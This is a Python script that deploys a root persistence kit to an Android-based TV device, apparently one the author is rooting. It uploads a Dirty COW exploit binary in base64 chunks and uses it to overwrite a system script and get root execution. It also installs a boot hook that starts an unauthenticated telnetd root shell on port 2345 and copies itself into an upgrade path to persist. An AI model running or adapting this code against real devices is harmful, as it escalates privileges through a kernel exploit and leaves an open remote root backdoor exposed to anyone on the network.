import base64
import hashlib
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from sh_tool import Shell

WORK = os.path.join(HERE, "x350_work", "persist")
D = "/data/data/com.stv.shellserver/files"
TARGET_SIZE = 1217

HOOK = """#!/system/bin/sh
BB=/system/bin/busybox
$BB uptime >> /data/local/qoder_hook.log 2>&1
$BB touch /data/local/empty_video
$BB mount -o bind /data/local/empty_video /tvconfig/video.ts >/dev/null 2>&1
$BB telnetd -l /system/bin/sh -p 2345 >/dev/null 2>&1 &
( $BB sleep 5; $BB mkdir -p /data/media/kdmConfig/upgrade; \\
  $BB cp /data/local/qoder_hook.sh /data/media/kdmConfig/upgrade/update.sh; \\
  $BB chmod 0755 /data/media/kdmConfig/upgrade/update.sh ) >/dev/null 2>&1 &
"""

INSTALLER = """#!/system/bin/sh
B=/system/bin/busybox
T=/data/local/tmp
S=$T
[ -f $S/qoder_hook.sh ] || S=/data/data/com.stv.shellserver/files
$B cp $S/qoder_hook.sh /data/local/qoder_hook.sh
$B mkdir -p /data/media/kdmConfig/upgrade
$B cp $S/qoder_hook.sh /data/media/kdmConfig/upgrade/update.sh
if [ "$S" != "$T" ]; then
 $B cp $S/dirtycow $S/cpu_dvfs_orig.sh $S/qoder_hook.sh $S/installer.sh $S/reroot.sh $T/
fi
$B chmod 0755 /data/local/qoder_hook.sh /data/media/kdmConfig/upgrade/update.sh $T/dirtycow $T/cpu_dvfs_orig.sh $T/qoder_hook.sh $T/installer.sh $T/reroot.sh
setprop persist.letv.debuggable 1
$B sh /data/local/qoder_hook.sh
{ $B ls -l /data/local/qoder_hook.sh /data/media/kdmConfig/upgrade/update.sh /data/property/persist.letv.debuggable $T; $B md5sum /data/local/qoder_hook.sh /data/media/kdmConfig/upgrade/update.sh $T/dirtycow $T/installer.sh $T/reroot.sh $T/qoder_hook.sh $T/cpu_dvfs_orig.sh; $B cat /data/property/persist.letv.debuggable; echo; } > /data/local/qoder_install.log 2>&1
$B chmod 666 /data/local/qoder_install.log
# """

REROOT = """#!/system/bin/sh
B=/system/bin/busybox
T=/data/local/tmp
cd $T || exit 1
./dirtycow installer.sh /system/bin/cpu_dvfs_scaling.sh || exit 1
setprop ctl.start cpudvfsscaling || exit 1
$B sleep 2
./dirtycow cpu_dvfs_orig.sh /system/bin/cpu_dvfs_scaling.sh
echo REROOT_DONE
"""


def pad_script(text, size=TARGET_SIZE):
    b = text.encode("utf-8")
    if len(b) > size:
        raise SystemExit("script too long: %d > %d" % (len(b), size))
    return b + b" " * (size - len(b))


def gen():
    os.makedirs(WORK, exist_ok=True)
    files = {
        "qoder_hook.sh": HOOK.encode(),
        "installer.sh": pad_script(INSTALLER),
        "reroot.sh": REROOT.encode(),
        "dirtycow": open(os.path.join(HERE, "s50air_work", "x350_exploits", "dirtycow"), "rb").read(),
        "cpu_dvfs_orig.sh": open(os.path.join(HERE, "x350_work", "cpu_dvfs_scaling.sh.orig"), "rb").read(),
    }
    for name, data in files.items():
        p = os.path.join(WORK, name)
        open(p, "wb").write(data)
        print("%-20s %6d bytes md5 %s" % (name, len(data), hashlib.md5(data).hexdigest()))
    if len(files["installer.sh"]) != TARGET_SIZE:
        raise SystemExit("installer size mismatch")
    return files


def upload(files):
    sh = Shell()
    try:
        for name, data in files.items():
            rem = D + "/" + name
            b64 = base64.b64encode(data).decode()
            sh.run("rm -f %s.b64 %s" % (rem, rem), wait=3)
            for i in range(0, len(b64), 3000):
                sh.run("busybox printf '%%s' '%s' >> %s.b64" % (b64[i:i + 3000], rem), wait=3)
            out = sh.run("busybox base64 -d %s.b64 > %s; rm -f %s.b64; busybox md5sum %s" % (rem, rem, rem, rem), wait=5)
            print("upload", name, "->", out.strip())
            if hashlib.md5(data).hexdigest() not in out:
                raise SystemExit("md5 mismatch after upload: " + name)
    finally:
        sh.close()


def install():
    sh = Shell()
    try:
        cmd = ("cd %s; rm -f /data/local/qoder_install.log; "
               "./dirtycow installer.sh /system/bin/cpu_dvfs_scaling.sh; echo DCOW=$?; "
               "setprop ctl.start cpudvfsscaling; echo START=$?; busybox sleep 3; "
               "./dirtycow cpu_dvfs_orig.sh /system/bin/cpu_dvfs_scaling.sh; echo RESTORE=$?; "
               "busybox md5sum /system/bin/cpu_dvfs_scaling.sh cpu_dvfs_orig.sh; "
               "echo ---INSTALL_LOG---; busybox cat /data/local/qoder_install.log 2>&1" % D)
        print(sh.run(cmd, wait=30))
    finally:
        sh.close()


if __name__ == "__main__":
    phase = sys.argv[1] if len(sys.argv) > 1 else "all"
    files = gen()
    if phase in ("upload", "all"):
        upload(files)
    if phase in ("install", "all"):
        install()
